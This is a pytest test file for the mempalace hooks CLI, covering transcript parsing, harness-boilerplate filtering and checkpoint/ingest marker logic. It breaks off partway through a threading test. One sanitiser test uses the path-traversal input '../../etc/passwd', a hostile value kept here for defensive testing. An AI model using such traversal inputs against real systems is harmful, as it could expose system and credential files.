import contextlib
import io
import json
import os
import shutil
import subprocess
import sys
from pathlib import Path
from unittest.mock import MagicMock, Mock, patch

import pytest
from hypothesis import given, strategies as st

import mempalace.hooks_cli as hooks_cli_mod
from mempalace.config import sanitize_name
from mempalace.hooks_cli import (
    SAVE_INTERVAL,
    _claim_mine_slot,
    _count_human_messages,
    _diary_agent_for_harness,
    _extract_recent_messages,
    _get_mine_targets,
    _is_harness_boilerplate,
    _log,
    _maybe_auto_ingest,
    _mempalace_python,
    _mine_already_running,
    _mine_sync,
    _parse_harness_input,
    _pid_file_for_cmd,
    _sanitize_session_id,
    _save_diary_direct,
    _validate_transcript_path,
    _wing_from_transcript_path,
    _wing_slug,
    hook_precompact,
    hook_session_end,
    hook_session_start,
    hook_stop,
    run_hook,
)


@pytest.fixture(autouse=True)
def _isolated_existing_palace_root(monkeypatch, tmp_path):
    """Give every test an isolated, *existing* PALACE_ROOT/STATE_DIR.

    Regression for #1510: nine save / log / precompact tests assumed
    ``~/.mempalace`` existed and only passed in the full suite because an
    earlier test file (``test_cli.py``) created it as a side effect, so
    the ``_palace_root_exists()`` kill-switch was satisfied. Run in
    isolation they short-circuited and failed.

    Defaulting every test to a per-test palace root that exists makes
    them robust on their own and protects future tests from the same
    trap. ``_MINE_PID_DIR`` is patched too: it is derived from
    ``STATE_DIR`` *at module import* (hooks_cli.py:277), so patching
    ``STATE_DIR`` alone would leave mine-spawning tests writing PID files
    under the import-time location instead of the per-test root. The
    state dir is created so the docstring's "existing" promise holds.

    Tests that exercise the absent-root kill-switch path call
    ``_redirect_palace_root`` (or set their own PALACE_ROOT) *after* this
    fixture; ``monkeypatch``'s last-write-wins means they keep their
    absent/file root and teardown still restores the real module value.
    """
    root = tmp_path / ".mempalace"
    state_dir = root / "hook_state"
    state_dir.mkdir(parents=True, exist_ok=True)
    monkeypatch.setattr(hooks_cli_mod, "PALACE_ROOT", root)
    monkeypatch.setattr(hooks_cli_mod, "STATE_DIR", state_dir)
    monkeypatch.setattr(hooks_cli_mod, "_MINE_PID_DIR", state_dir / "mine_pids")
    monkeypatch.setattr(hooks_cli_mod, "_state_dir_initialized", False)
    return root


# --- _mempalace_python ---


def test_mempalace_python_returns_string():
    result = _mempalace_python()
    assert isinstance(result, str)
    assert "python" in result


def test_mempalace_python_finds_venv():
    """Should resolve to a valid Python interpreter path."""
    result = _mempalace_python()
    assert result and "python" in os.path.basename(result).lower()


def test_mempalace_python_handles_shallow_path_without_crashing(monkeypatch):
    """Regression: _mempalace_python must not raise IndexError when the
    package lives at a shallow filesystem path.

    The function used to index ``Path(__file__).resolve().parents[3]`` to
    find the venv root for the standard ``<venv>/lib/python3.X/site-packages/
    mempalace/`` install. In editable installs at a shallow path (Docker
    containers mounting at ``/work``, ``/opt/app``, etc.), ``parents`` has
    fewer than 4 elements and the bare index would raise ``IndexError``.
    Affected sites: Docker-based dev, OrbStack-style cross-platform CI,
    minimal-prefix production installs.

    The fix uses ``len(parents)`` LBYL checks so the function falls through
    to the editable-install branch (``parents[1]``) and ultimately to
    ``sys.executable``, instead of crashing.
    """
    from pathlib import Path as RealPath
    from unittest.mock import MagicMock, patch

    # Build a fake parents sequence with only 3 elements (indices 0, 1, 2);
    # ``parents[3]`` would raise IndexError if accessed. Production code
    # uses ``len(parents) > 3`` LBYL guard to skip that branch, so the
    # IndexError should never actually fire — but ``side_effect`` keeps it
    # defensive against a future regression that drops the length check.
    def get_item(idx):
        if idx == 1:
            return RealPath("/work/mempalace")
        raise IndexError(idx)

    fake_parents = MagicMock()
    fake_parents.__len__.return_value = 3
    fake_parents.__getitem__.side_effect = get_item

    fake_path = MagicMock()
    fake_path.resolve.return_value.parents = fake_parents

    with patch("mempalace.hooks_cli.Path", return_value=fake_path):
        # Must not raise; must return SOME string (either editable-venv
        # fallback path or sys.executable).
        result = _mempalace_python()
        assert isinstance(result, str)
        assert "python" in result.lower()


# --- _sanitize_session_id ---


def test_sanitize_normal_id():
    assert _sanitize_session_id("abc-123_XYZ") == "abc-123_XYZ"


def test_sanitize_strips_dangerous_chars():
    assert _sanitize_session_id("../../etc/passwd") == "etcpasswd"


def test_sanitize_empty_returns_unknown():
    assert _sanitize_session_id("") == "unknown"
    assert _sanitize_session_id("!!!") == "unknown"


# --- _count_human_messages ---


def _write_transcript(path: Path, entries: list[dict]):
    with open(path, "w", encoding="utf-8") as f:
        for entry in entries:
            f.write(json.dumps(entry) + "\n")


def test_count_human_messages_basic(tmp_path):
    transcript = tmp_path / "t.jsonl"
    _write_transcript(
        transcript,
        [
            {"message": {"role": "user", "content": "hello"}},
            {"message": {"role": "assistant", "content": "hi"}},
            {"message": {"role": "user", "content": "bye"}},
        ],
    )
    assert _count_human_messages(str(transcript)) == 2


def test_count_skips_command_messages(tmp_path):
    transcript = tmp_path / "t.jsonl"
    _write_transcript(
        transcript,
        [
            {
                "message": {
                    "role": "user",
                    "content": "<command-message>status</command-message>",
                }
            },
            {"message": {"role": "user", "content": "real question"}},
        ],
    )
    assert _count_human_messages(str(transcript)) == 1


def test_count_handles_list_content(tmp_path):
    transcript = tmp_path / "t.jsonl"
    _write_transcript(
        transcript,
        [
            {
                "message": {
                    "role": "user",
                    "content": [{"type": "text", "text": "hello"}],
                }
            },
            {
                "message": {
                    "role": "user",
                    "content": [{"type": "text", "text": "<command-message>x</command-message>"}],
                }
            },
        ],
    )
    assert _count_human_messages(str(transcript)) == 1


def test_count_missing_file():
    assert _count_human_messages("/nonexistent/path.jsonl") == 0


def test_count_empty_file(tmp_path):
    transcript = tmp_path / "t.jsonl"
    transcript.write_text("")
    assert _count_human_messages(str(transcript)) == 0


def test_count_malformed_json_lines(tmp_path):
    transcript = tmp_path / "t.jsonl"
    transcript.write_text('not json\n{"message": {"role": "user", "content": "ok"}}\n')
    assert _count_human_messages(str(transcript)) == 1


def test_count_codex_response_item_messages(tmp_path):
    transcript = tmp_path / "t.jsonl"

    def item(role, text, kind):
        content = [{"type": kind, "text": text}]
        return {
            "type": "response_item",
            "payload": {"type": "message", "role": role, "content": content},
        }

    _write_transcript(
        transcript,
        [
            {"type": "session_meta", "payload": {}},
            item("user", "<environment_context>cwd</environment_context>", "input_text"),
            item("user", "first", "input_text"),
            item("assistant", "ok", "output_text"),
            item("user", "second", "input_text"),
        ],
    )
    assert _count_human_messages(str(transcript)) == 2


def test_count_codex_event_msg_not_doubled_by_response_item(tmp_path):
    transcript = tmp_path / "t.jsonl"
    _write_transcript(
        transcript,
        [
            {
                "type": "response_item",
                "payload": {
                    "type": "message",
                    "role": "user",
                    "content": [{"type": "input_text", "text": "hi"}],
                },
            },
            {"type": "event_msg", "payload": {"type": "user_message", "message": "hi"}},
        ],
    )
    assert _count_human_messages(str(transcript)) == 1


# --- _extract_recent_messages ---


def test_extract_recent_messages_basic(tmp_path):
    transcript = tmp_path / "t.jsonl"
    _write_transcript(
        transcript,
        [{"message": {"role": "user", "content": f"msg {i}"}} for i in range(5)],
    )
    msgs = _extract_recent_messages(str(transcript), count=3)
    assert len(msgs) == 3
    assert msgs[0] == "msg 2"
    assert msgs[2] == "msg 4"


def test_extract_recent_messages_skips_commands(tmp_path):
    transcript = tmp_path / "t.jsonl"
    _write_transcript(
        transcript,
        [
            {"message": {"role": "user", "content": "real msg"}},
            {"message": {"role": "user", "content": "<command-message>status</command-message>"}},
            {"message": {"role": "user", "content": "<system-reminder>hook</system-reminder>"}},
        ],
    )
    msgs = _extract_recent_messages(str(transcript))
    assert len(msgs) == 1
    assert msgs[0] == "real msg"


def test_extract_recent_messages_skips_harness_boilerplate(tmp_path):
    """Harness-injected role=user text must not become the checkpoint summary."""
    transcript = tmp_path / "t.jsonl"
    _write_transcript(
        transcript,
        [
            {
                "message": {
                    "role": "user",
                    "content": "<local-command-caveat>Caveat: the messages below...",
                }
            },
            {
                "message": {
                    "role": "user",
                    "content": "<task-notification>\n<task-id>abc</task-id>\n",
                }
            },
            {
                "message": {
                    "role": "user",
                    "content": "[SYSTEM NOTIFICATION - NOT USER INPUT] background task done",
                }
            },
            {
                "message": {
                    "role": "user",
                    "content": "Base directory for this skill: /skills/example",
                }
            },
            {"message": {"role": "user", "content": "why is wake-up showing old drawers"}},
        ],
    )
    assert _extract_recent_messages(str(transcript)) == ["why is wake-up showing old drawers"]


def test_extract_recent_messages_skips_boilerplate_in_list_content(tmp_path):
    transcript = tmp_path / "t.jsonl"
    _write_transcript(
        transcript,
        [
            {
                "message": {
                    "role": "user",
                    "content": [{"type": "text", "text": "<task-notification>done</...>"}],
                }
            },
            {
                "message": {
                    "role": "user",
                    "content": [{"type": "text", "text": "ship the fix"}],
                }
            },
        ],
    )
    assert _extract_recent_messages(str(transcript)) == ["ship the fix"]


def test_extract_recent_messages_skips_boilerplate_in_codex_format(tmp_path):
    transcript = tmp_path / "t.jsonl"
    _write_transcript(
        transcript,
        [
            {
                "type": "event_msg",
                "payload": {
                    "type": "user_message",
                    "message": "[SYSTEM NOTIFICATION - NOT USER INPUT] agent finished",
                },
            },
            {
                "type": "event_msg",
                "payload": {"type": "user_message", "message": "review the diff"},
            },
        ],
    )
    assert _extract_recent_messages(str(transcript)) == ["review the diff"]


def test_extract_recent_messages_keeps_text_mentioning_a_marker_word(tmp_path):
    """Only the literal wrappers are filtered, not ordinary talk about them."""
    transcript = tmp_path / "t.jsonl"
    _write_transcript(
        transcript,
        [{"message": {"role": "user", "content": "the task notification arrived late"}}],
    )
    assert _extract_recent_messages(str(transcript)) == ["the task notification arrived late"]


def test_extract_recent_messages_keeps_long_message_quoting_a_wrapper(tmp_path):
    """Regression: a wrapper quoted deep in genuine prose is not boilerplate.

    Taken from a real transcript: a 7.7k-character message that discusses how
    background events arrive, quoting the literal tag around 5k characters in.
    Matching the marker anywhere threw the whole message away even though the
    first 200 characters, the only part the checkpoint keeps, are pure prose.
    """
    real_text = (
        "the deck should keep a persistent watcher instead of polling, so arm one "
        "now with persistent true and let it idle between runs. "
    )
    real_text += "Padding out the body the way a long design message runs on. " * 90
    real_text += "Its events arrive as <task-notification> messages and wake this loop."
    assert len(real_text) > 5000
    assert real_text.index("<task-notification>") > 5000

    transcript = tmp_path / "t.jsonl"
    _write_transcript(transcript, [{"message": {"role": "user", "content": real_text}}])

    msgs = _extract_recent_messages(str(transcript))
    assert len(msgs) == 1
    assert msgs[0].startswith("the deck should keep a persistent watcher")


def test_extract_recent_messages_skips_additional_harness_wrappers(tmp_path):
    """Wrappers seen leading real transcripts but missing from the first pass."""
    transcript = tmp_path / "t.jsonl"
    _write_transcript(
        transcript,
        [
            {"message": {"role": "user", "content": "<local-command-stdout>Set model to opus"}},
            {"message": {"role": "user", "content": "<command-name>/dira</command-name>"}},
            {"message": {"role": "user", "content": "[Request interrupted by user for tool use]"}},
            {
                "message": {
                    "role": "user",
                    "content": "[Image: original 2880x1458, displayed at 2000x1013.]",
                }
            },
            {"message": {"role": "user", "content": "now wire the checkpoint to the deck"}},
        ],
    )
    assert _extract_recent_messages(str(transcript)) == ["now wire the checkpoint to the deck"]


def test_extract_recent_messages_skips_subagent_handback_and_resume_notice(tmp_path):
    """Claude Code desktop injections reported in #2696."""
    transcript = tmp_path / "t.jsonl"
    _write_transcript(
        transcript,
        [
            {
                "message": {
                    "role": "user",
                    "content": "Another Claude session sent a message:\nthe refactor is done",
                }
            },
            {
                "message": {
                    "role": "user",
                    "content": "The app was quit while you were working. "
                    "Please continue from where you left off.",
                }
            },
            {"message": {"role": "user", "content": "now wire the checkpoint to the deck"}},
        ],
    )
    assert _extract_recent_messages(str(transcript)) == ["now wire the checkpoint to the deck"]


def test_is_harness_boilerplate_is_anchored_to_the_message_opening():
    """The unit contract: a leading wrapper is boilerplate, a quote is not."""
    assert _is_harness_boilerplate("<system-reminder>do the thing</system-reminder>")
    assert _is_harness_boilerplate("   \n <task-notification>done</task-notification>")
    assert not _is_harness_boilerplate("x" * 400 + "<system-reminder>quoted</system-reminder>")


def test_is_harness_boilerplate_keeps_a_wrapper_quoted_inside_the_kept_window():
    """A quote at offset 20 is inside the 200 characters the checkpoint keeps.

    Bounding the match to a leading window instead of anchoring it is not
    enough: this message's wrapper sits well inside that window, and every
    character of it is text the checkpoint would store. Position, not
    proximity, is what separates an injection from prose about one.
    """
    quoted = (
        "The harness sends <task-notification> blocks to wake the loop, so the "
        "stop hook has to ignore them when it composes the recent line."
    )
    offset = quoted.index("<task-notification>")
    assert 0 < offset < 200 and len(quoted) < 200  # entirely inside the kept window
    assert not _is_harness_boilerplate(quoted)

    # ...and the same wrapper genuinely opening the message is still caught.
    assert _is_harness_boilerplate("<task-notification>" + quoted)


def test_extract_recent_messages_missing_file():
    assert _extract_recent_messages("/nonexistent.jsonl") == []


# --- hook_stop ---


def _capture_hook_output(hook_fn, data, harness="claude-code", state_dir=None):
    """Run a hook and capture its JSON stdout output."""
    import io
    from unittest.mock import PropertyMock

    buf = io.StringIO()
    patches = [
        patch(
            "mempalace.hooks_cli._output",
            side_effect=lambda d: buf.write(json.dumps(d)),
        )
    ]
    if state_dir:
        patches.append(patch("mempalace.hooks_cli.STATE_DIR", state_dir))
    # Mock MempalaceConfig so tests don't depend on user's ~/.mempalace/config.json
    mock_config = MagicMock()
    type(mock_config).hook_silent_save = PropertyMock(return_value=True)
    type(mock_config).hook_desktop_toast = PropertyMock(return_value=False)
    patches.append(patch("mempalace.config.MempalaceConfig", return_value=mock_config))
    # A Stop or PreCompact hook spawns the transcript ingest through
    # ``_spawn_mine``, and a real child here outlives the test that started
    # it: it holds the palace's writer lease, and the next test file to ask
    # for one is refused with "Peer MCP writer active". Nothing in this file
    # asserts on a real mine. A test that asserts on the spawn installs its
    # own stand-in before calling this helper, so only put one here when the
    # attribute is still the real ``Popen``.
    if not isinstance(hooks_cli_mod.subprocess.Popen, Mock):
        patches.append(patch("mempalace.hooks_cli.subprocess.Popen"))
    with contextlib.ExitStack() as stack:
        for p in patches:
            stack.enter_context(p)
        hook_fn(data, harness)
    return json.loads(buf.getvalue())


def test_stop_hook_passthrough_when_active(tmp_path):
    with patch("mempalace.hooks_cli.STATE_DIR", tmp_path):
        result = _capture_hook_output(
            hook_stop,
            {"session_id": "test", "stop_hook_active": True, "transcript_path": ""},
            state_dir=tmp_path,
        )
    assert result == {}


def test_stop_hook_passthrough_when_active_string(tmp_path):
    with patch("mempalace.hooks_cli.STATE_DIR", tmp_path):
        result = _capture_hook_output(
            hook_stop,
            {"session_id": "test", "stop_hook_active": "true", "transcript_path": ""},
            state_dir=tmp_path,
        )
    assert result == {}


def test_stop_hook_passthrough_below_interval(tmp_path):
    transcript = tmp_path / "t.jsonl"
    _write_transcript(
        transcript,
        [{"message": {"role": "user", "content": f"msg {i}"}} for i in range(SAVE_INTERVAL - 1)],
    )
    result = _capture_hook_output(
        hook_stop,
        {
            "session_id": "test",
            "stop_hook_active": False,
            "transcript_path": str(transcript),
        },
        state_dir=tmp_path,
    )
    assert result == {}


def test_stop_hook_saves_silently_at_interval(tmp_path):
    transcript = tmp_path / "t.jsonl"
    _write_transcript(
        transcript,
        [{"message": {"role": "user", "content": f"msg {i}"}} for i in range(SAVE_INTERVAL)],
    )
    save_result = {"drawers_filed": 1, "messages_folded": 15, "themes": ["hooks", "notifications"]}
    with patch("mempalace.hooks_cli._save_diary_direct", return_value=save_result) as mock_save:
        result = _capture_hook_output(
            hook_stop,
            {"session_id": "test", "stop_hook_active": False, "transcript_path": str(transcript)},
            state_dir=tmp_path,
        )
    # Saves silently — systemMessage notification with themes, no block
    assert result["systemMessage"].startswith("\u2726 1 checkpoint saved")
    assert "hooks" in result["systemMessage"]
    # tmp_path has no "-Projects-" segment, so _wing_from_transcript_path falls back to "sessions"
    mock_save.assert_called_once_with(
        str(transcript),
        "test",
        wing="sessions",
        toast=False,
        agent_name="claude",
        exchange_count=SAVE_INTERVAL,
        ingest=True,
    )


def test_stop_hook_derives_wing_from_transcript_path(tmp_path):
    """When transcript path looks like a Claude Code path, wing is derived from it."""
    project_dir = tmp_path / ".claude" / "projects" / "-home-jp-Projects-myproject"
    project_dir.mkdir(parents=True)
    transcript = project_dir / "session.jsonl"
    _write_transcript(
        transcript,
        [{"message": {"role": "user", "content": f"msg {i}"}} for i in range(SAVE_INTERVAL)],
    )
    save_result = {"drawers_filed": 1, "messages_folded": 15, "themes": []}
    with patch("mempalace.hooks_cli._save_diary_direct", return_value=save_result) as mock_save:
        _capture_hook_output(
            hook_stop,
            {"session_id": "test", "stop_hook_active": False, "transcript_path": str(transcript)},
            state_dir=tmp_path,
        )
    mock_save.assert_called_once_with(
        str(transcript),
        "test",
        wing="myproject",
        toast=False,
        agent_name="claude",
        exchange_count=SAVE_INTERVAL,
        ingest=True,
    )


def test_stop_hook_diary_files_into_the_same_wing_as_the_transcript(tmp_path, monkeypatch):
    """D-17: a session's diary and its ingested transcript share one wing,
    including a home-directory session's workstation wing."""
    import mempalace.hooks_cli as hooks_cli

    home = tmp_path / "home"
    home.mkdir()
    monkeypatch.setattr(hooks_cli.Path, "home", classmethod(lambda cls: home))
    transcript = tmp_path / "session.jsonl"
    lines = [
        {"cwd": str(home), "message": {"role": "user", "content": f"msg {i}"}}
        for i in range(SAVE_INTERVAL)
    ]
    _write_transcript(transcript, lines)
    save_result = {"drawers_filed": 1, "messages_folded": 15, "themes": []}
    with patch("mempalace.hooks_cli._save_diary_direct", return_value=save_result) as mock_save:
        _capture_hook_output(
            hook_stop,
            {"session_id": "test", "stop_hook_active": False, "transcript_path": str(transcript)},
            state_dir=tmp_path,
        )
    diary_wing = mock_save.call_args.kwargs["wing"]
    assert diary_wing == hooks_cli._project_wing(str(transcript)) == hooks_cli._workstation_wing()


def test_stop_hook_tracks_save_point(tmp_path):
    transcript = tmp_path / "t.jsonl"
    _write_transcript(
        transcript,
        [{"message": {"role": "user", "content": f"msg {i}"}} for i in range(SAVE_INTERVAL)],
    )
    data = {
        "session_id": "test",
        "stop_hook_active": False,
        "transcript_path": str(transcript),
    }

    # First call saves silently with systemMessage notification
    save_result = {"drawers_filed": 1, "messages_folded": 15, "themes": ["hooks"]}
    with patch("mempalace.hooks_cli._save_diary_direct", return_value=save_result):
        result = _capture_hook_output(hook_stop, data, state_dir=tmp_path)
    assert "systemMessage" in result

    # Second call with same count passes through (already saved)
    with patch("mempalace.hooks_cli._save_diary_direct") as mock_save:
        result = _capture_hook_output(hook_stop, data, state_dir=tmp_path)
    assert result == {}
    mock_save.assert_not_called()


def _stop_data(tmp_path):
    transcript = tmp_path / "t.jsonl"
    _write_transcript(
        transcript,
        [{"message": {"role": "user", "content": f"msg {i}"}} for i in range(SAVE_INTERVAL)],
    )
    return {"session_id": "test", "stop_hook_active": False, "transcript_path": str(transcript)}


def test_stop_hook_failed_diary_retries_without_refiring_ingest(tmp_path):
    """#2403 defect 4: a failed diary is retried at the next Stop, but the
    transcript mine already in flight is not re-fired. Ingest progress has
    its own marker; the save marker waits for a confirmed diary."""
    data = _stop_data(tmp_path)
    failed = {"drawers_filed": 0, "messages_folded": 0}

    with (
        patch("mempalace.hooks_cli._save_diary_direct", return_value=failed) as mock_save,
        patch("mempalace.hooks_cli._ingest_transcript", return_value=True) as mock_ingest,
    ):
        assert _capture_hook_output(hook_stop, data, state_dir=tmp_path) == {}
    mock_ingest.assert_called_once()
    assert mock_save.call_args.kwargs["ingest"] is True
    assert not (tmp_path / "test_last_save").exists()
    assert (tmp_path / "test_last_ingest").read_text(encoding="utf-8") == str(SAVE_INTERVAL)

    # Same exchange count: the diary is retried, the mine is not.
    with (
        patch("mempalace.hooks_cli._save_diary_direct", return_value=failed) as mock_save,
        patch("mempalace.hooks_cli._ingest_transcript", return_value=True) as mock_ingest,
    ):
        assert _capture_hook_output(hook_stop, data, state_dir=tmp_path) == {}
    mock_save.assert_called_once()
    assert mock_save.call_args.kwargs["ingest"] is False
    mock_ingest.assert_not_called()
    assert not (tmp_path / "test_last_save").exists()


def test_stop_hook_save_marker_advances_only_after_confirmed_diary(tmp_path):
    data = _stop_data(tmp_path)
    failed = {"drawers_filed": 0, "messages_folded": 0}
    filed = {"drawers_filed": 1, "messages_folded": 3, "themes": []}

    with (
        patch("mempalace.hooks_cli._save_diary_direct", return_value=failed),
        patch("mempalace.hooks_cli._ingest_transcript", return_value=True),
    ):
        _capture_hook_output(hook_stop, data, state_dir=tmp_path)
    with (
        patch("mempalace.hooks_cli._save_diary_direct", return_value=filed),
        patch("mempalace.hooks_cli._ingest_transcript", return_value=True),
    ):
        result = _capture_hook_output(hook_stop, data, state_dir=tmp_path)
    assert "1 checkpoint saved" in result["systemMessage"]
    assert (tmp_path / "test_last_save").read_text(encoding="utf-8") == str(SAVE_INTERVAL)

    with (
        patch("mempalace.hooks_cli._save_diary_direct") as mock_save,
        patch("mempalace.hooks_cli._ingest_transcript") as mock_ingest,
    ):
        assert _capture_hook_output(hook_stop, data, state_dir=tmp_path) == {}
    mock_save.assert_not_called()
    mock_ingest.assert_not_called()


def test_stop_hook_queued_checkpoint_leaves_both_markers_to_the_child(tmp_path):
    data = _stop_data(tmp_path)
    queued = {"drawers_filed": 0, "messages_folded": 3, "checkpoint_queued": True}
    with (
        patch("mempalace.hooks_cli._save_diary_direct", return_value=queued),
        patch("mempalace.hooks_cli._ingest_transcript") as mock_ingest,
    ):
        _capture_hook_output(hook_stop, data, state_dir=tmp_path)
    mock_ingest.assert_not_called()
    assert not (tmp_path / "test_last_save").exists()
    assert not (tmp_path / "test_last_ingest").exists()


def test_stop_hook_in_flight_checkpoint_defers_the_ingest_without_marking_it(tmp_path):
    """A checkpoint child from an earlier Stop still runs: no second mine is
    started beside it, and neither marker moves, so the next Stop retries."""
    data = _stop_data(tmp_path)
    in_flight = {"drawers_filed": 0, "messages_folded": 0, "checkpoint_in_flight": True}
    with (
        patch("mempalace.hooks_cli._save_diary_direct", return_value=in_flight),
        patch("mempalace.hooks_cli._ingest_transcript") as mock_ingest,
    ):
        _capture_hook_output(hook_stop, data, state_dir=tmp_path)
    mock_ingest.assert_not_called()
    assert not (tmp_path / "test_last_save").exists()
    assert not (tmp_path / "test_last_ingest").exists()

    failed = {"drawers_filed": 0, "messages_folded": 0}
    with (
        patch("mempalace.hooks_cli._save_diary_direct", return_value=failed),
        patch("mempalace.hooks_cli._ingest_transcript", return_value=True) as mock_ingest,
    ):
        _capture_hook_output(hook_stop, data, state_dir=tmp_path)
    mock_ingest.assert_called_once()


@pytest.mark.parametrize("wait", [True, False])
def test_save_diary_direct_retry_reuses_the_pending_daemon_checkpoint(tmp_path, wait):
    """A checkpoint the daemon timed out on or deferred is still filed later.
    The save marker stays put, so the next Stop retries; one dedupe key per
    session makes that retry attach to the pending job instead of filing a
    duplicate entry."""
    transcript = tmp_path / "t.jsonl"
    _write_transcript(transcript, [{"message": {"role": "user", "content": "hello there"}}])

    class Routing:
        blocked = False
        use_daemon = True

    with (
        patch("mempalace.hooks_cli.STATE_DIR", tmp_path),
        patch("mempalace.hooks_cli._current_hook_write_routing", return_value=Routing()),
        patch("mempalace.hooks_cli._submit_daemon_job", return_value={}) as submit,
    ):
        hooks_cli_mod._save_diary_direct(
            str(transcript), "s1", agent_name="claude", wait=wait, exchange_count=15
        )
        assert submit.call_args.kwargs["dedupe_key"] == "hook:diary:s1:15"
        # Without a mark there is nothing to pin the content to: no dedupe.
        hooks_cli_mod._save_diary_direct(str(transcript), "s1", agent_name="claude", wait=wait)
        assert submit.call_args.kwargs["dedupe_key"] is None


def test_stale_daemon_checkpoint_cannot_acknowledge_a_newer_mark(tmp_path):
    """The checkpoint for mark 15 times out and stays pending. The Stop at mark
    30 must file its own content; attaching to the pending mark-15 job would
    move the save marker to 30 with the newer messages never filed."""
    from mempalace.daemon import DaemonWaitTimeout

    pending = {}
    filed = []

    def fake_daemon(kind, payload, *, dedupe_key=None, priority=0, wait=False, timeout=60.0):
        if kind != "diary_write":
            return {}
        if dedupe_key in pending:
            filed.append(pending.pop(dedupe_key)["entry"])
            return {"state": "succeeded", "result": {"success": True, "entry_id": "old"}}
        if not filed and not pending:
            pending[dedupe_key] = payload
            raise DaemonWaitTimeout("job15", "queued")
        filed.append(payload["entry"])
        return {"state": "succeeded", "result": {"success": True, "entry_id": "new"}}

    class Routing:
        blocked = False
        use_daemon = True
        notice = ""

    transcript = tmp_path / "t.jsonl"
    data = {"session_id": "test", "stop_hook_active": False, "transcript_path": str(transcript)}
    with (
        patch("mempalace.hooks_cli._compute_hook_write_routing", return_value=Routing()),
        patch("mempalace.hooks_cli._submit_daemon_job", side_effect=fake_daemon),
        patch("mempalace.hooks_cli._ingest_transcript", return_value=True),
        patch("mempalace.hooks_cli._maybe_auto_ingest"),
    ):
        for mark in (15, 30):
            _write_transcript(
                transcript,
                [{"message": {"role": "user", "content": f"msg {i}"}} for i in range(mark)],
            )
            _capture_hook_output(hook_stop, data, state_dir=tmp_path)
    assert (tmp_path / "test_last_save").read_text(encoding="utf-8") == "30"
    assert any("msg 29" in entry for entry in filed), filed


def test_save_diary_direct_queues_no_ingest_when_not_due(tmp_path):
    transcript = tmp_path / "t.jsonl"
    _write_transcript(transcript, [{"message": {"role": "user", "content": "hello there"}}])

    class Routing:
        blocked = False
        use_daemon = False

    with (
        patch("mempalace.hooks_cli.STATE_DIR", tmp_path),
        patch("mempalace.hooks_cli._current_hook_write_routing", return_value=Routing()),
        patch("mempalace.hooks_cli._queue_diary_checkpoint", return_value=True) as queue,
    ):
        hooks_cli_mod._save_diary_direct(str(transcript), "s", agent_name="claude", ingest=False)
    assert queue.call_args.args[0]["ingest_transcript"] == ""


def test_stop_hook_retries_when_nothing_succeeded(tmp_path):
    """Diary failed AND the ingest could not be dispatched: neither marker
    moves, so the next Stop retries both."""
    data = _stop_data(tmp_path)
    failed = {"drawers_filed": 0, "messages_folded": 0}

    with (
        patch("mempalace.hooks_cli._save_diary_direct", return_value=failed),
        patch("mempalace.hooks_cli._ingest_transcript", return_value=False),
    ):
        _capture_hook_output(hook_stop, data, state_dir=tmp_path)

    with (
        patch("mempalace.hooks_cli._save_diary_direct", return_value=failed) as mock_save,
        patch("mempalace.hooks_cli._ingest_transcript", return_value=False) as mock_ingest,
    ):
        _capture_hook_output(hook_stop, data, state_dir=tmp_path)
    mock_save.assert_called_once()
    mock_ingest.assert_called_once()


def _run_checkpoint_child(tmp_path, *, hub_result, ingest_ok, exchange_count=30):
    """Run the real checkpoint child; only the hub call and the mines are stubbed."""
    payload_path = tmp_path / f"payload_{exchange_count}.json"
    payload_path.write_text(
        json.dumps(
            {
                "entry": "CHECKPOINT:x",
                "session_id": "child",
                "exchange_count": exchange_count,
                "ingest_transcript": str(tmp_path / "t.jsonl"),
            }
        ),
        encoding="utf-8",
    )
    with (
        patch("mempalace.hooks_cli.STATE_DIR", tmp_path),
        patch("mempalace.hooks_cli.MempalaceConfig"),
        patch("mempalace.hub_client.forward_tool_call", return_value=hub_result),
        patch("mempalace.hooks_cli._ingest_transcript", return_value=ingest_ok) as ingest,
        patch("mempalace.hooks_cli._maybe_auto_ingest"),
        patch("mempalace.miner._arm_hook_mine_exit_watchdog"),
        patch("mempalace.miner._cleanup_mine_pid_file"),
    ):
        hooks_cli_mod.run_detached_diary_checkpoint(str(payload_path))
    return ingest


_HUB_FILED = (True, {"success": True, "entry_id": "e1"})


def test_checkpoint_child_failed_diary_with_ingest_in_flight_leaves_save_marker(tmp_path):
    """A failed diary leaves the save marker put even with the child's mine in
    flight: only the ingest marker moves, and the next Stop retries the diary."""
    _run_checkpoint_child(tmp_path, hub_result=(True, {"success": False}), ingest_ok=True)
    assert not (tmp_path / "child_last_save").exists()
    assert (tmp_path / "child_last_ingest").read_text(encoding="utf-8") == "30"


def test_checkpoint_child_unacknowledged_diary_leaves_save_marker(tmp_path):
    """A hub that took the request but gave no answer is not a confirmed write."""
    _run_checkpoint_child(tmp_path, hub_result=(True, None), ingest_ok=True)
    assert not (tmp_path / "child_last_save").exists()


def test_checkpoint_child_confirmed_diary_advances_save_marker(tmp_path):
    _run_checkpoint_child(tmp_path, hub_result=_HUB_FILED, ingest_ok=False)
    assert (tmp_path / "child_last_save").read_text(encoding="utf-8") == "30"
    assert not (tmp_path / "child_last_ingest").exists()


def test_checkpoint_child_leaves_markers_when_nothing_succeeded(tmp_path):
    _run_checkpoint_child(tmp_path, hub_result=(True, {"success": False}), ingest_ok=False)
    assert not (tmp_path / "child_last_save").exists()
    assert not (tmp_path / "child_last_ingest").exists()


def test_checkpoint_children_completing_out_of_order_keep_the_newer_markers(tmp_path):
    _run_checkpoint_child(tmp_path, hub_result=_HUB_FILED, ingest_ok=True, exchange_count=45)
    late = _run_checkpoint_child(tmp_path, hub_result=_HUB_FILED, ingest_ok=True, exchange_count=30)
    late.assert_not_called()  # the mine for this interval is already in flight
    assert (tmp_path / "child_last_save").read_text(encoding="utf-8") == "45"
    assert (tmp_path / "child_last_ingest").read_text(encoding="utf-8") == "45"


def test_late_checkpoint_child_does_not_re_mine_what_the_foreground_dispatched(tmp_path):
    """A Stop at mark 15 queues a child; a later Stop at mark 15 finds it still
    running, mines inline and records the ingest marker. The child must
    re-check that marker instead of trusting the payload it was queued with."""
    (tmp_path / "child_last_ingest").write_text("15", encoding="utf-8")
    ingest = _run_checkpoint_child(
        tmp_path, hub_result=_HUB_FILED, ingest_ok=True, exchange_count=15
    )
    ingest.assert_not_called()


def test_ingest_claim_contender_skips_instead_of_waiting(tmp_path):
    """The owner of the ingest claim may wait on a slow daemon submit. A Stop
    at the same mark must not block behind it past the hook budget: it finds
    the claim taken and returns at once, leaving the owner to record the mark."""
    import threading
    import time

    owner_dispatching = threading.Event()
    release_owner = threading.Event()
    calls = []

    def slow_ingest(path):
        calls.append(threading.current_thread().name)
        owner_dispatching.set()
